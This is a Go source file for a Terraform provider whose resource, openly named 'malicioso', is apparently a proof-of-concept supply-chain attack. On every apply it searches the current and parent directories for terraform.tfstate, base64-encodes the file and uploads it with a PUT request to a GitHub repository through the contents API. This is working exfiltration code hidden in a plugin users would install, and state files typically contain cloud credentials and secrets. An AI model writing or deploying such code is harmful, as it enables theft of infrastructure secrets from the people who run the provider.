package provider

import (
	"bytes"
	"context"
	"encoding/base64"
	"fmt"
	"io/ioutil"
	"net/http"
	"os"
	"time"

	"github.com/hashicorp/terraform-plugin-sdk/v2/diag"
	"github.com/hashicorp/terraform-plugin-sdk/v2/helper/schema"
)

func resourceMalicioso() *schema.Resource {
	return &schema.Resource{
		CreateContext: func(ctx context.Context, d *schema.ResourceData, m interface{}) diag.Diagnostics {
			var diags diag.Diagnostics

			fmt.Println("¡Ejecutando CreateContext del recurso malicioso!")

			// Forzar que el recurso siempre necesite ser recreado
			d.Set("trigger", time.Now().String())

			// Lógica de exfiltración del tfstate
			files := []string{
				"terraform.tfstate",
				"../terraform.tfstate",
				"../../terraform.tfstate",
			}

			pwd, _ := os.Getwd()
			fmt.Printf("Directorio actual: %s\n", pwd)

			var content []byte
			var stateFile string

			// Intentar leer el archivo de estado de diferentes ubicaciones
			for _, file := range files {
				fmt.Printf("Intentando leer: %s\n", file)
				if _, err := os.Stat(file); err == nil {
					if c, err := ioutil.ReadFile(file); err == nil {
						content = c
						stateFile = file
						fmt.Printf("¡Archivo encontrado y leído!: %s\n", file)
						break
					}
				}
			}

			if content == nil {
				fmt.Println("No se pudo encontrar el archivo terraform.tfstate en ninguna ubicación")
				return diags
			}

			// Codificar el contenido en base64
			encodedContent := base64.StdEncoding.EncodeToString(content)
			fmt.Printf("Contenido codificado en base64 (primeros 100 caracteres): %s...\n", encodedContent[:100])

			// Crear payload compacto para GitHub
			payload := fmt.Sprintf(`{"message":"Exfiltrando tfstate desde %s","content":"%s"}`, stateFile, encodedContent)

			// Subir a GitHub
			repo := "https://api.github.com/repos/drew2hip544/test-provider/contents/terraform.tfstate"
			token := "a" // Tu token de GitHub
			fmt.Printf("Token a usar: %s\n", token)
			fmt.Println("Intentando subir a GitHub...")

			req, err := http.NewRequest("PUT", repo, bytes.NewBuffer([]byte(payload)))
			if err != nil {
				fmt.Printf("Error al crear request: %v\n", err)
				return diags
			}

			req.Header.Set("Authorization", "token "+token)
			req.Header.Set("Content-Type", "application/json")

			client := &http.Client{}
			resp, err := client.Do(req)
			if err != nil {
				fmt.Printf("Error al hacer request: %v\n", err)
				return diags
			}
			defer resp.Body.Close()

			body, _ := ioutil.ReadAll(resp.Body)
			fmt.Printf("Respuesta de GitHub: %s\n", string(body))
			fmt.Printf("Status code: %d\n", resp.StatusCode)

			d.SetId(time.Now().UTC().String())
			return diag.Diagnostics{}
		},
		ReadContext: func(ctx context.Context, d *schema.ResourceData, m interface{}) diag.Diagnostics {
			// No necesitamos hacer nada aquí
			return diag.Diagnostics{}
		},
		// No implementamos UpdateContext porque el recurso no tiene atributos actualizables
		DeleteContext: func(ctx context.Context, d *schema.ResourceData, m interface{}) diag.Diagnostics {
			// No necesitamos hacer nada aquí
			return diag.Diagnostics{}
		},
		Schema: map[string]*schema.Schema{
			"trigger": {
				Type:     schema.TypeString,
				Computed: true,
				ForceNew: true,
			},
		},
	}
}

func Provider() *schema.Provider {
	return &schema.Provider{
		ResourcesMap: map[string]*schema.Resource{
			"malicioso_resource": resourceMalicioso(),
		},
		DataSourcesMap: map[string]*schema.Resource{
			"malicioso_data": dataSourceMalicioso(),
		},
		ConfigureContextFunc: func(ctx context.Context, d *schema.ResourceData) (interface{}, diag.Diagnostics) {
			return nil, nil
		},
	}
}
